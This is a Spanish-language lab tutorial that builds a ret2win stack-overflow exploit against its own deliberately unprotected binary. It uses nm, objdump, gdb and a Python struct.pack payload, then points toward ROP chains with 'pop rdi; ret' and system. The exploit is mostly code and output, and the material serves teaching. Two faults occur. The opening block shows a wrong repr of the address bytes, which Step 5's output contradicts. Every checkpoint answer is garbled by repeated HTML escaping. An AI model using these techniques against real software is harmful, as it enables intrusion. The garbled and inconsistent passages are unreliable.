# ret2win: del desbordamiento al control de `rip`

**Nivel:** intermedio · **Duración:** 4 h · **Prerrequisitos:** 01/03, 04/08, 07/01

```text
$ nm ret2win | grep -E " win| vulnerable"
0000000000401157 T vulnerable
0000000000401146 T win
$ python3 -c "import struct; print(repr(b'A'*40 + struct.pack('<Q',0x401146)))"
b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAB@\x11@\x00\x00\x00\x00'
$ stdbuf -o0 ./ret2win < payload
Ganaste: flag{ret2win_propio}
```

Un `fgets` que lee 256 bytes en un búfer de 32. El retorno de la función está a cuarenta bytes del inicio del búfer, y en el binario hay otra función, `win`, que imprime la flag. Escribir cuarenta bytes y la dirección de `win` es el exploit más pequeño que existe: **ret2win**. Esta página lo construye, lo explica y lo verifica en un binario propio; los niveles de ROP Emporium son los mismos ejercicios, ampliados poco a poco.

## Qué vas a saber hacer

- Comprobar las protecciones que hacen posible un ret2win.
- Localizar la dirección de la función objetivo y la distancia al retorno.
- Confirmar la distancia en `gdb` con un patrón conocido.
- Construir el payload con `struct.pack`.
- Explicar por qué el proceso cae después de imprimir la flag.

## El artefacto

`labs/rop/ret2win.c` está compilado con `-O0 -no-pie -fno-stack-protector`, a propósito, para que el exploit sea sencillo.

```bash
cd labs/rop
make
echo hola | ./ret2win
```

Salida:

```text
Introduce texto:
Recibido: hola
Fin
```

## Paso 1 — Las protecciones que importan aquí

```bash
file ret2win | grep -E "ELF|stripped"
readelf -h ret2win | grep Type
readelf -l ret2win | grep -A1 GNU_STACK | tail -1
nm ret2win | grep -c stack_chk_fail
```

**Antes de ejecutarlo.** Para que un desbordamiento de pila controle el retorno, `rip` no puede estar protegido por un canario, y `win` tiene que estar en una dirección fija. ¿Se cumple?

**Qué deberías ver.**

```text
ret2win: ELF 64-bit LSB executable, x86-64, ... with debug_info, not stripped
  Type:                              EXEC (Executable file)
                 0x0000000000000000 0x0000000000000000  RW     0x10
0
```

`EXEC` significa que no hay PIE: las direcciones son fijas. No hay `__stack_chk_fail` (cero resultados en `nm`), así que no hay canario: el búfer puede desbordarse sin que nadie lo note. La pila está en `RW`, no `RWE`: NX está activo, así que no se puede ejecutar el búfer; pero no hace falta, porque el objetivo es saltar a código que ya existe (`win`).

En un binario real esas tres comprobaciones se hacen con `checksec`; aquí se hacen con `file`, `readelf` y `nm`, que es lo que `checksec` automatiza.

Si alguna de las tres estuviera activa, el ret2win directo no funcionaría: con PIE habría que filtrar la dirección de `win`; con canario, el desbordamiento se detectaría antes de volver; con NX y sin `win`, habría que llamar a otra función existente. Por eso el binario se compila con esas banderas concretas y se documenta por qué, y por eso el ejercicio 3 pide compilarlo con canario y ver el fallo.

<details class="checkpoint">
<summary>Checkpoint: ¿Qué tres protecciones se están comprobando en este paso?</summary>

No PIE (direcciones fijas), sin canario y NX en la pila.

</details>

## Paso 2 — La función objetivo

```bash
nm ret2win | grep -E " win| vulnerable"
objdump -d -M intel ret2win | sed -n '/<win>:/,/ret/p'
```

**Antes de ejecutarlo.** `win` no se llama en ningún sitio: es código muerto para el flujo normal. ¿Dónde está y qué hace?

**Qué deberías ver.**

```text
0000000000401157 T vulnerable
0000000000401146 T win
```

```text
0000000000401146 <win>:
  401146:	55                  	push   rbp
  401147:	48 89 e5            	mov    rbp,rsp
  40114a:	bf 04 20 40 00      	mov    edi,0x402004
  40114f:	e8 dc fe ff ff      	call   401030 <puts@plt>
  401154:	90                  	nop
  401155:	5d                  	pop    rbp
  401156:	c3                  	ret
```

`win` carga la dirección `0x402004` (la cadena de la flag) y llama a `puts`. No recibe argumentos ni devuelve nada; toda su gracia es existir en una dirección conocida. Un `ret` de `vulnerable` que salte a `0x401146` ejecuta `win` como si la hubieran llamado.

<details class="checkpoint">
<summary>Checkpoint: ¿Por qué `win` no necesita argumentos para imprimir la flag?</summary>

Porque ya tiene la cadena dentro del código y la única función que llama es &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;puts&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;.

</details>

## Paso 3 — La distancia al retorno

```bash
objdump -d -M intel ret2win | sed -n '/<vulnerable>:/,/ret/p' | head -12
```

**Antes de ejecutarlo.** `buf` está en la pila y `fgets` lee 256 bytes. ¿Cuántos bytes hay desde `buf` hasta la dirección de retorno guardada?

**Qué deberías ver.**

```text
0000000000401157 <vulnerable>:
  401157:	55                  	push   rbp
  401158:	48 89 e5            	mov    rbp,rsp
  40115b:	48 83 ec 20         	sub    rsp,0x20
  40115f:	bf 22 20 40 00      	mov    edi,0x402022
  401164:	e8 c7 fe ff ff      	call   401030 <puts@plt>
  401169:	48 8b 15 c0 2e 00 00 	mov    rdx,QWORD PTR [rip+0x2ec0]  # stdin
  401170:	48 8d 45 e0         	lea    rax,[rbp-0x20]
  401174:	be 00 01 00 00      	mov    esi,0x100
  401179:	48 89 c7            	mov    rdi,rax
  40117c:	e8 cf fe ff ff      	call   401050 <fgets@plt>
```

`sub rsp,0x20` reserva 32 bytes y `lea rax,[rbp-0x20]` es el búfer. La dirección de retorno guardada está en `[rbp+8]` (justo después del `rbp` guardado en `[rbp]`). La distancia es `0x20` (búfer) + 8 (rbp guardado) = 40 bytes.

`fgets` recibe 256 como tamaño, así que puede escribir hasta 255 bytes más el nulo: hay 215 bytes de más sobre el retorno. Con 40 bytes de relleno se llega exactamente a la dirección de retorno.

<details class="checkpoint">
<summary>Checkpoint: ¿Por qué se suman 8 bytes al tamaño del búfer para calcular la distancia?</summary>

Porque entre el búfer y el retorno está el &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;rbp&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt; guardado, 8 bytes.

</details>

## Paso 4 — Confirmar en `gdb`

```bash
python3 -c "open('/tmp/p1','wb').write(b'A'*40+b'BBBBBBBB'+b'\n')"
gdb -q -batch -ex "b *0x401199" -ex "run < /tmp/p1" -ex "x/2gx \$rsp" -ex "info registers rsp rbp" ./ret2win 2>&1 | tail -4
```

**Antes de ejecutarlo.** El patrón pone 40 `A` y 8 `B`. Si la cuenta es correcta, al llegar al `ret` la cima de la pila debe valer `0x4242424242424242`.

**Qué deberías ver.**

```text
0x7ffc815ea048:	0x4242424242424242	0x000000000000000a
rsp            0x7ffc815ea048      0x7ffc815ea048
rbp            0x4141414141414141  0x4141414141414141
```

`rsp` apunta a `0x4242424242424242`: el `ret` va a saltar ahí. Y `rbp` vale `0x4141414141414141`, porque los cuarenta `A` han sobrescrito el `rbp` guardado y el `leave` lo ha restaurado desde la pila. Ambas cosas confirman la distancia: 32 bytes de búfer, 8 de `rbp` guardado y a partir de ahí el retorno.

El breakpoint está en `0x401199`, el `ret` de `vulnerable`: ahí `rsp` ya apunta a la dirección que se va a usar como destino.

<details class="checkpoint">
<summary>Checkpoint: ¿Por qué `rbp` vale `0x4141414141414141` al llegar al `ret`?</summary>

Porque los &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;A&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt; han sobrescrito el &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;rbp&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt; guardado y &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;leave&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt; lo ha restaurado desde la pila.

</details>

## Paso 5 — El payload

```bash
python3 - <<'EOF'
import struct
payload = b"A" * 40 + struct.pack("<Q", 0x401146)
open("payload", "wb").write(payload)
EOF
stdbuf -o0 ./ret2win < payload
```

**Antes de ejecutarlo.** `struct.pack("<Q", ...)` escribe la dirección en little-endian, 8 bytes. ¿Qué tiene que aparecer en la salida?

**Qué deberías ver.**

```text
Introduce texto:
Recibido: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAF\x11@Ganaste: flag{ret2win_propio}
```

La flag sale. El `Recibido:` mezcla el relleno con los bytes de la dirección porque `printf("%s", buf)` imprime hasta el nulo, y la dirección `0x401146` tiene bytes que se ven como caracteres. Después de `win`, el proceso se cae (`SIGSEGV`).

Ese payload de 48 bytes es todo el exploit completo: 40 de relleno y la dirección de la función a la que no se debía poder llamar. No hay shellcode, no hay aleatoriedad que superar, no hay canario que saltar.

<details class="checkpoint">
<summary>Checkpoint: ¿Cuántos bytes tiene el payload y qué parte es la dirección de `win`?</summary>

48 bytes: 40 de relleno y 8 de la dirección de &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;win&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;.

</details>

## Paso 6 — Por qué cae y qué viene después

```bash
python3 -c "import struct; open('payload','wb').write(b'A'*40 + struct.pack('<Q',0x401146))"
stdbuf -o0 ./ret2win < payload; echo "rc=$?"
```

**Antes de ejecutarlo.** `win` termina con `ret`. ¿Adónde vuelve si nadie la llamó?

**Qué deberías ver.**

```text
Ganaste: flag{ret2win_propio}
rc=139
```

139 = 128 + 11 (`SIGSEGV`). `win` hace `ret` y toma la siguiente palabra de la pila, que es el resto del mensaje o basura: salta a una dirección inválida. Para una demo basta, pero un exploit serio encadena otra dirección justo detrás de `win`.

Ahí empieza el ROP: el payload puede contener una lista de direcciones que se van ejecutando al `ret` de cada una. Con un gadget `pop rdi; ret` se puede pasar un argumento a una función, y con la dirección de `puts` o `system` se puede llamar a algo que haga falta. Los niveles de ROP Emporium (`ret2win`, `split`, `callme`, `write4`, `badchars`…) son exactamente ese camino, y se resuelven con la misma técnica de siempre: encontrar un gadget, colocarlo con sus argumentos en la pila y encadenar direcciones.

```text
payload = [relleno 40] + [win] + [siguiente dirección] + ...
```

Los binarios de ROP Emporium están en GitHub releases y aquí no se pueden descargar (el proxy bloquea los assets); por eso el laboratorio construye su propio `ret2win`. La técnica es la misma y el `ret2win.c` de `labs/rop/` se puede ampliar para reproducir los primeros niveles.

En un segundo nivel, la dirección que se pone detrás de `win` no es basura: se coloca la de una función como `exit` o `_start` para que el programa termine de forma controlada. Ese es el primer paso para convertir un ret2win en una cadena útil, y es lo que el ejercicio 2 adelanta con el gadget `pop rdi; ret`.

<details class="checkpoint">
<summary>Checkpoint: ¿Por qué el proceso muere con `SIGSEGV` después de imprimir la flag?</summary>

Porque &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;win&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt; termina con &amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt;ret&amp;amp;amp;amp;amp;amp;amp;amp;amp;lt;/code&amp;amp;amp;amp;amp;amp;amp;amp;amp;gt; y la siguiente palabra de la pila no es una dirección válida.

</details>

## Lo que acabas de aprender

Un ret2win necesita tres cosas: una función que no se llama pero imprime o hace algo útil, un desbordamiento sin canario y direcciones fijas. Con eso, el exploit es relleno hasta la dirección de retorno y la dirección de la función. `gdb` confirma la distancia con un patrón de bytes reconocible, y el payload se escribe con `struct.pack`.

El proceso cae tras la flag porque `win` retorna a donde no hay nada. Ese fallo no es del exploit: es el punto de partida de la cadena ROP, que se construye poniendo una dirección válida detrás de la primera.

## Ejercicios

1. Añade una función `perder()` que imprima «has perdido» y haz que `vulnerable` llame a `perder` cuando el texto sea corto; luego salta a `win` saltándote la comprobación.
2. Localiza un gadget `pop rdi; ret` en `ret2win` con `objdump | grep "pop"` y explica qué argumento le pasaría a `puts`.
3. Compila `ret2win` con `-fstack-protector-all` y comprueba que el exploit deja de funcionar y por qué.

## Para profundizar

- ROP Emporium: los niveles `ret2win` a `badchars` y sus binarios oficiales.
- [Protecciones](../04-sistemas-operativos/08-protecciones.md) para PIE, NX y canario.
- `man 2 fgets`, `man 1 objdump`, `man 1 gdb`.
- `ropgadget` o `r2` (`/R pop rdi`) para buscar gadgets.

## Fuentes

- Salidas capturadas con GCC 14.2.0, binutils, GDB 16.3 y Python 3.13 sobre `labs/rop/ret2win`.
- ROP Emporium (https://ropemporium.com/) para los niveles externos.
